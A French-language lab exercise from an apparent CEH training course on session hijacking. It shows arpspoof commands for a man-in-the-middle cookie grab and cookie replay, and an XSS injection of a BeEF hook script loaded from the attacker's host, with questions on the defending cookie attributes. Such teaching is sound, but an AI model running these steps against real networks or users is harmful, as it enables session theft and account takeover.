# Jour 11 : Session Hijacking

**Durée** : 2h · **Niveau** : Intermédiaire · **Module CEH 11**

## Objectifs
- Appliquer le Module 11 (`11. Session Hijacking.pdf`) : vol de session côté réseau et côté application.
- Reproduire le vol de cookie de session par MITM (`sessionhijackingwithmitm.txt`) et par XSS avec BeEF (`session sniffing.txt`).
- Comprendre les protections : cookies `HttpOnly`/`Secure`/`SameSite`, régénération de session.

## Environnement
Kali + 2e VM (victime) + cible `altoromutual.com` (démo IBM prévue pour cet usage) ou DVWA.

## Partie A : détournement de session par MITM (réseau)
1. Reprends l'ARP poisoning du jour 8 (`sessionhijackingwithmitm.txt`) :
   ```bash
   sudo su
   echo 1 > /proc/sys/net/ipv4/ip_forward
   arpspoof -t <IP_victime> <IP_routeur>     # terminal 2
   arpspoof -t <IP_routeur> <IP_victime>     # terminal 3
   ```
2. Filtre Wireshark `http.cookie`. Connecte-toi côté victime sur `altoromutual.com` (`jsmith` / `demo1234`), récupère le cookie de session visible en clair.
3. Rejoue ce cookie dans ton propre navigateur (en remplaçant le cookie via les outils développeur) pour accéder à la session de la victime sans connaître son mot de passe.

## Partie B : détournement de session par XSS (application), avec BeEF
4. `sudo apt install beef-xss` puis lance BeEF, change le mot de passe par défaut, ouvre `http://127.0.0.1:3000/ui/panel`.
5. Injecte le hook dans un champ vulnérable au XSS (jour 12 à venir, ici en avance sur une page de test) :
   ```html
   <script src="http://<IP_Kali>:3000/hook.js"></script>
   ```
6. Depuis la VM victime déjà connectée, ouvre l'URL contenant ce script. Observe dans BeEF le navigateur « accroché » et les informations de session exposées.

## Questions
1. Quelle différence entre un détournement de session réseau (MITM) et applicatif (XSS) ?
2. Pourquoi l'attribut `HttpOnly` empêche-t-il le vol de cookie par JavaScript mais pas par MITM en clair ?
3. Que change la régénération de l'identifiant de session après authentification ?

## Livrable (rapport)
- Capture du cookie intercepté par MITM et preuve de la reprise de session.
- Capture de BeEF montrant le navigateur accroché.
- Tableau : vecteur d'attaque / protection qui l'empêche.
- Réponses aux 3 questions.
